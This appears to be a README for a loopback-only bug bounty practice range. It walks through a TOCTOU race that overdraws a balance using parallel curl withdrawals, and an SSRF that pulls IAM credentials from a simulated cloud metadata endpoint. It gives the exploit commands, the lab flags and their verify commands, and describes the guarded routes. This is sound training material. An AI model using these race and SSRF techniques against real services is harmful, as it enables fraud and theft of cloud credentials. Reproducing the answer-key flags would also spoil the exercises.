# Chapter 26 Bug Bounty Practice Range (Loopback Only)

A deliberately vulnerable local practice target containing the chapter's high-value bug classes:
1. **TOCTOU Race Condition (`race`)**: Overrunning an account balance through parallel withdrawals before the deduction commits.
2. **SSRF to Cloud Metadata (`ssrf`)**: Leaking AWS IAM role credentials from simulated Instance Metadata Service (IMDS).

Refuses non-loopback clients. Safe for testing on your own machine with `curl`, Burp Suite, or Go scripts.

---

## 1. Start the Target

```sh
go run ./cmd/range
# Running on http://127.0.0.1:8626 (catalog at http://127.0.0.1:8626/labs)
```

---

## 2. Attack the Labs

### Lab 1: Race Condition (TOCTOU Balance Overrun)
The account starts with a **$10** balance. Send 10 concurrent requests of $10 each:

```sh
for i in {1..10}; do
  curl -s -X POST http://127.0.0.1:8626/v0/withdraw \
       -H "Content-Type: application/json" \
       -d '{"amount": 10}' &
done
wait
```

Observe that multiple requests succeed, driving the balance negative and revealing `FLAG{toctou_race_balance_overrun_9412}`.
Verify your flag:
```sh
curl -G http://127.0.0.1:8626/verify --data-urlencode "lab=race" --data-urlencode "flag=FLAG{toctou_race_balance_overrun_9412}"
```

Then test the guarded route (`/v1/withdraw`) — atomicity serializes the check and deduct, ensuring only 1 request succeeds and the rest receive `400 Bad Request`.

---

### Lab 2: SSRF to Cloud Metadata (IMDSv1)
Target the simulated IAM metadata endpoint through the unvalidated fetcher:

```sh
curl -s -X POST http://127.0.0.1:8626/v0/fetch \
     -H "Content-Type: application/json" \
     -d '{"url":"http://127.0.0.1:8626/latest/meta-data/iam/security-credentials/production-role"}'
```

Extract the IAM session token flag (`FLAG{ssrf_imds_v1_stolen_iam_creds_8130}`) and verify:
```sh
curl -G http://127.0.0.1:8626/verify --data-urlencode "lab=ssrf" --data-urlencode "flag=FLAG{ssrf_imds_v1_stolen_iam_creds_8130}"
```

Then test the guarded route (`/v1/fetch`) — the safe dialer blocks loopback, private RFC 1918, and link-local ranges, returning `403 Forbidden`.

---

## 3. Run Automated Tests

```sh
go test -v .
# Or run the complete automated exploit PoC:
./run.sh
```
